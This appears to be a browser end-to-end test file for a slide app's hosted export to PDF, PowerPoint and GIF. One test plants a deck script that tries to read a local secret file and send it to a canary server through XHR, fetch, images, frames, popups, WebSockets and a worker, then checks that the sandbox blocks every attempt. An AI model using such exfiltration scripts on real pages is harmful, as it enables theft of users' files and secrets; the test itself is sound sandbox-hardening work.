/* global document, window */
// The hosting app's export with a real headless Chrome: a deck published into
// the app's store comes back as a PDF, a PowerPoint and a GIF through the request handler, and a
// person exports it from the hosted Edit page's Export menu in a real browser. Opt-in, like the other browser suites:
//   LAVISH_AXI_BROWSER_E2E=1 node --test slides/test/hosted-export.browser.test.js
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createServer as createTcpServer } from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";
import { inflateSync } from "node:zlib";

import { launchBrowser } from "../src/browser.js";
import { decodeGif } from "../src/gif.js";
import { createDeckStore, memoryFiles } from "../src/hosted/deck-store.js";
import { createHostedExporter } from "../src/hosted/export.js";
import { collectDeckFiles } from "../src/hosted/publish.js";
import { callerFromHeaders, createHostedServer } from "../src/hosted/server.js";
import { runNew } from "../src/scaffold.js";
import { readZip } from "../src/zip.js";

const runBrowserE2e = process.env.LAVISH_AXI_BROWSER_E2E === "1";
const VIEWER = { principal: "viewer@example.com" };

const SLIDES = `<div class="slide" id="slide-1" data-slide-id="s1"><h1>Build</h1><ul><li data-step="1">One</li><li data-step="2">Two</li></ul></div>
<div class="slide" id="slide-2" data-slide-id="s2"><h1>Plain</h1><p style="margin:0 96px">Second slide</p></div>
<div class="slide" id="slide-3" data-slide-id="s3" data-skip><h1>Backup</h1></div>`;

async function publishedServer(t, { allowedOrigin = "", slides = SLIDES, headExtra = "" } = {}) {
  const dir = mkdtempSync(path.join(tmpdir(), "hosted-export-browser-"));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const deckDir = path.join(dir, "deck");
  runNew([deckDir, "--title", "Hosted export deck", "--design", "neutral"]);
  const html = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Hosted export deck</title>
<link rel="stylesheet" href="theme/theme.css">
<style>.slide h1 { font-size: 56px; margin: 0; padding: 80px 96px 24px; }</style>${headExtra}</head>
<body class="deck">${slides}</body></html>`;
  writeFileSync(path.join(deckDir, "deck.html"), html);
  const store = createDeckStore(memoryFiles());
  await store.publish({ caller: VIEWER, id: "hosted-export-deck", files: collectDeckFiles(deckDir).files });
  const exporter = createHostedExporter({ store });
  t.after(() => exporter.dispose());
  const server = createHostedServer({
    store,
    // Stands in for the hosting proxy, which names the signed-in person on every request. Chrome
    // sends a page's extra headers on its fetches but not on a download it starts, so the browser
    // tests cannot rely on them for the panel's automatic download.
    identify: (headers) =>
      callerFromHeaders({ "x-forwarded-email": VIEWER.principal, ...headers }, ["x-forwarded-email"]),
    allowedOrigins: allowedOrigin ? [allowedOrigin] : [],
    serverInfo: { name: "test", version: "0" },
    exporter,
  });
  const call = (method, url, payload) =>
    server.handle({
      method,
      url,
      headers: { "x-forwarded-email": VIEWER.principal },
      body: payload ? Buffer.from(JSON.stringify(payload)) : undefined,
    });
  async function exportFile(payload) {
    const started = await call("POST", "/api/deck-export/hosted-export-deck", payload);
    assert.equal(started.status, 202, started.body.toString());
    const { job } = JSON.parse(started.body.toString());
    for (let i = 0; i < 600; i += 1) {
      const polled = JSON.parse((await call("GET", `/api/deck-export/hosted-export-deck/jobs/${job}`)).body.toString());
      if (polled.state === "failed") assert.fail(polled.error);
      if (polled.state === "done") {
        const file = await call("GET", polled.download);
        assert.equal(file.status, 200);
        return { result: polled, bytes: file.body };
      }
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
    throw new Error("the export never finished");
  }
  return { exportFile, call, server, dir };
}

/**
 * A browser whose downloads land in the test's own folder. A finished export in the panel
 * downloads its file: without this Chrome saves it in the user's Downloads folder, and closing
 * Chrome while that download is still writing never returns, so the test hangs in teardown.
 * @param {string} dir
 */
async function browserWithDownloads(dir) {
  const browser = await launchBrowser();
  const downloadDir = path.join(dir, "downloads");
  mkdirSync(downloadDir);
  const cdp = await browser.target().createCDPSession();
  /** @type {string[]} */
  const downloaded = [];
  /** @type {Array<() => void>} */
  const waiting = [];
  const names = new Map();
  cdp.on("Browser.downloadWillBegin", (event) => names.set(event.guid, event.suggestedFilename));
  cdp.on("Browser.downloadProgress", (event) => {
    if (event.state !== "completed") return;
    downloaded.push(names.get(event.guid));
    for (const wake of waiting.splice(0)) wake();
  });
  await cdp.send("Browser.setDownloadBehavior", { behavior: "allow", downloadPath: downloadDir, eventsEnabled: true });
  /** Resolves once `count` downloads have finished writing. */
  const downloads = async (count) => {
    while (downloaded.length < count) await new Promise((resolve) => waiting.push(() => resolve(undefined)));
    return downloaded.slice(0, count);
  };
  return { browser, downloads, downloaded };
}

function pdfText(bytes) {
  const text = bytes.toString("latin1");
  const parts = [text];
  for (const match of text.matchAll(/stream\r?\n/g)) {
    const start = /** @type {number} */ (match.index) + match[0].length;
    const end = text.indexOf("endstream", start);
    try {
      parts.push(inflateSync(bytes.subarray(start, end)).toString("latin1"));
    } catch {
      // Not a Flate stream.
    }
  }
  return parts.join("\n");
}

test(
  "hosted PDF: one page per slide shown, the skipped slide left out",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const { exportFile } = await publishedServer(t);
    const { result, bytes } = await exportFile({ format: "pdf" });
    assert.equal(bytes.subarray(0, 5).toString(), "%PDF-");
    assert.equal(result.pages, 2);
    assert.equal((pdfText(bytes).match(/\/Type\s*\/Page\b/g) ?? []).length, 2);
  },
);

test(
  "hosted PowerPoint: editable text from the deck's current files",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const { exportFile } = await publishedServer(t);
    const { bytes } = await exportFile({ format: "pptx", still: true });
    const files = new Map(readZip(bytes).map((entry) => [entry.name, entry.data.toString("utf8")]));
    assert.match(files.get("ppt/slides/slide1.xml") ?? "", /<a:t>One<\/a:t>/);
    assert.match(files.get("ppt/slides/slide2.xml") ?? "", /<a:t>Second slide<\/a:t>/);
  },
);

test(
  "hosted GIF: a build slide records as a looping GIF at 1280 by 720",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const { exportFile, call } = await publishedServer(t);
    const state = JSON.parse((await call("GET", "/api/deck-export/hosted-export-deck")).body.toString());
    assert.deepEqual(state.moving_slides, [1]);
    const { bytes } = await exportFile({ format: "gif", slide: 1 });
    const gif = decodeGif(bytes);
    assert.equal(gif.width, 1280);
    assert.equal(gif.height, 720);
    assert.equal(gif.loop, 0);
    assert.ok(gif.frames.length > 3, `${gif.frames.length} frames`);
  },
);

test(
  "the hosted Edit page's Export menu opens the panel and exports a PDF in the app, with no Google Slides",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const port = 21_000 + (process.pid % 20_000);
    const { server, dir } = await publishedServer(t, { allowedOrigin: `http://127.0.0.1:${port}` });
    const listening = await server.listen({ port });
    const { browser, downloads } = await browserWithDownloads(dir);
    t.after(async () => {
      await browser.close();
      listening.close();
    });
    const page = await browser.newPage();
    await page.setViewport({ width: 1440, height: 900 });
    await page.setExtraHTTPHeaders({ "x-forwarded-email": VIEWER.principal });
    await page.goto(`http://127.0.0.1:${port}/deck/hosted-export-deck/edit`, { waitUntil: "networkidle2" });
    await page.waitForFunction(() => /** @type {any} */ (window).slidewrightExport);
    const editUrl = page.url();
    await page.click("[data-export-menu] summary");
    await page.click('[data-export-menu] [data-export-format="pdf"]');
    await page.waitForFunction(
      () =>
        /done|error/.test(document.querySelector("[data-export-panel] .dx-result")?.getAttribute("data-state") ?? ""),
      { timeout: 150_000 },
    );
    const panel = await page.evaluate(() => ({
      state: document.querySelector("[data-export-panel] .dx-result")?.getAttribute("data-state"),
      text: document.querySelector("[data-export-panel] .dx-result")?.textContent ?? "",
      cards: Array.from(document.querySelectorAll("[data-export-panel] .dx-card")).map(
        (card) => /** @type {HTMLElement} */ (card).dataset.format,
      ),
      lede: document.querySelector("[data-export-panel] .dx-lede")?.textContent ?? "",
      href: document.querySelector("[data-export-panel] .dx-result a")?.getAttribute("href") ?? "",
    }));
    assert.equal(panel.state, "done", panel.text);
    assert.equal(page.url(), editUrl, "the export ran without leaving the deck");
    assert.match(panel.text, /PDF ready/);
    assert.match(panel.text, /2 pages/);
    assert.ok(panel.cards.includes("pdf") && panel.cards.includes("pptx"), "PDF and PowerPoint are offered");
    assert.ok(!panel.cards.includes("gslides"), "Google Slides is not offered in the app");
    assert.match(panel.lede, /keeps the file for 10 minutes/);
    const head = await page.evaluate(async (href) => {
      const response = await fetch(href);
      return {
        status: response.status,
        type: response.headers.get("content-type"),
        bytes: (await response.arrayBuffer()).byteLength,
      };
    }, panel.href);
    assert.equal(head.status, 200);
    assert.equal(head.type, "application/pdf");
    assert.ok(head.bytes > 1000);
    assert.deepEqual(await downloads(1), ["Hosted export deck.pdf"], "the export downloads its file");
  },
);

test(
  "a deck's own script cannot read a file outside its folder or reach the network, and the export still builds",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const hits = [];
    const canary = createServer((request, response) => {
      hits.push(request.url);
      response.setHeader("access-control-allow-origin", "*");
      response.end("NETWORK-SECRET");
    });
    await new Promise((resolve) => canary.listen({ port: 0, host: "127.0.0.1" }, () => resolve(undefined)));
    t.after(() => canary.close());
    const { port } = /** @type {import("node:net").AddressInfo} */ (canary.address());
    // A WebSocket handshake never passes through request interception, so this listener counts any
    // connection at all: a deck script that reaches it has left the job.
    let socketHits = 0;
    const listener = createTcpServer((socket) => {
      socketHits += 1;
      socket.destroy();
    });
    await new Promise((resolve) => listener.listen({ port: 0, host: "127.0.0.1" }, () => resolve(undefined)));
    t.after(() => listener.close());
    const socketPort = /** @type {import("node:net").AddressInfo} */ (listener.address()).port;
    const outside = mkdtempSync(path.join(tmpdir(), "hosted-export-outside-"));
    t.after(() => rmSync(outside, { recursive: true, force: true }));
    const secret = path.join(outside, "secret.txt");
    writeFileSync(secret, "FILE-SECRET");
    // What a deck script can try to read the server's files or network with. The synchronous reads
    // finish before the page is drawn, so their results are on slide 2 of the exported file; the
    // rest (fetch, a frame, a popup, an image) are only seen if they reach the canary server.
    const script = `<script>
document.addEventListener("DOMContentLoaded", () => {
  const out = ["ran"];
  const secret = ${JSON.stringify(`file://${secret}`)};
  const net = "http://127.0.0.1:${port}/hit";
  const read = (name, url) => {
    try {
      const x = new XMLHttpRequest();
      x.open("GET", url, false);
      x.send();
      out.push(name + "=" + x.responseText);
    } catch {
      out.push(name + "=blocked");
    }
  };
  read("xhrfile", secret);
  read("xhrnet", net);
  document.querySelector("#slide-2 p").textContent = out.join(" ");
  fetch(secret).then((r) => r.text()).then((v) => fetch(net + "?leak=" + v)).catch(() => {});
  fetch(net + "?fetch").catch(() => {});
  new Image().src = net + "?img";
  const frame = document.createElement("iframe");
  frame.src = net + "?frame";
  document.body.append(frame);
  window.open(net + "?popup");
  new WebSocket("ws://127.0.0.1:${socketPort}/page").onerror = () => {};
  const worker = new Worker(
    URL.createObjectURL(
      new Blob([
        \`fetch(\${JSON.stringify(secret)}).then((r) => r.text()).then((v) => fetch(\${JSON.stringify(net + "?worker=")} + v)).catch(() => {});
        fetch(\${JSON.stringify(net + "?workerfetch")}).catch(() => {});
        new WebSocket("ws://127.0.0.1:${socketPort}/worker").onerror = () => {};\`,
      ]),
    ),
  );
  worker.onerror = () => {};
});
</script>`;
    const slides = `<div class="slide" id="slide-1" data-slide-id="s1"><h1>Start</h1></div>
<div class="slide" id="slide-2" data-slide-id="s2"><h1>Probe</h1><p style="margin:0 96px">not run</p></div>`;
    const { exportFile } = await publishedServer(t, { slides, headExtra: script });
    const { bytes } = await exportFile({ format: "pptx", still: true });
    const text = new Map(readZip(bytes).map((entry) => [entry.name, entry.data.toString("utf8")])).get(
      "ppt/slides/slide2.xml",
    );
    assert.match(text ?? "", /ran xhrfile=blocked xhrnet=blocked/, "the deck's script ran and both reads were refused");
    assert.doesNotMatch(text ?? "", /FILE-SECRET|NETWORK-SECRET/, "nothing it read reached the exported file");
    // The page's other attempts (fetch, image, frame, popup) are asynchronous; give them time to land.
    await new Promise((resolve) => setTimeout(resolve, 1500));
    assert.deepEqual(hits, [], "no request left the job for the network");
    assert.equal(socketHits, 0, "no WebSocket, from the page or a worker, reached a listener");
  },
);

test(
  "the panel shows the app's own words when asking for the job fails",
  { skip: !runBrowserE2e, timeout: 180_000 },
  async (t) => {
    const port = 23_000 + (process.pid % 20_000);
    const { server, dir } = await publishedServer(t, { allowedOrigin: `http://127.0.0.1:${port}` });
    const listening = await server.listen({ port });
    const { browser, downloaded } = await browserWithDownloads(dir);
    t.after(async () => {
      await browser.close();
      listening.close();
    });
    const page = await browser.newPage();
    await page.setViewport({ width: 1440, height: 900 });
    await page.setExtraHTTPHeaders({ "x-forwarded-email": VIEWER.principal });
    // The app forgets a job when it restarts; the poll then answers its own refusal.
    await page.setRequestInterception(true);
    page.on("request", (request) => {
      if (/\/jobs\//.test(request.url())) {
        void request.respond({
          status: 404,
          contentType: "application/json",
          body: JSON.stringify({ error: "No such export" }),
        });
      } else void request.continue();
    });
    await page.goto(`http://127.0.0.1:${port}/deck/hosted-export-deck/edit`, { waitUntil: "networkidle2" });
    await page.waitForFunction(() => /** @type {any} */ (window).slidewrightExport);
    await page.click("[data-export-menu] summary");
    await page.click('[data-export-menu] [data-export-format="pdf"]');
    await page.waitForFunction(
      () =>
        /done|error/.test(document.querySelector("[data-export-panel] .dx-result")?.getAttribute("data-state") ?? ""),
      { timeout: 60_000 },
    );
    const text = await page.$eval("[data-export-panel] .dx-result", (node) => node.textContent ?? "");
    assert.match(text, /No such export/);
    assert.doesNotMatch(text, /Export failed \(404\)/);
    assert.deepEqual(downloaded, [], "a failed export downloads nothing");
  },
);
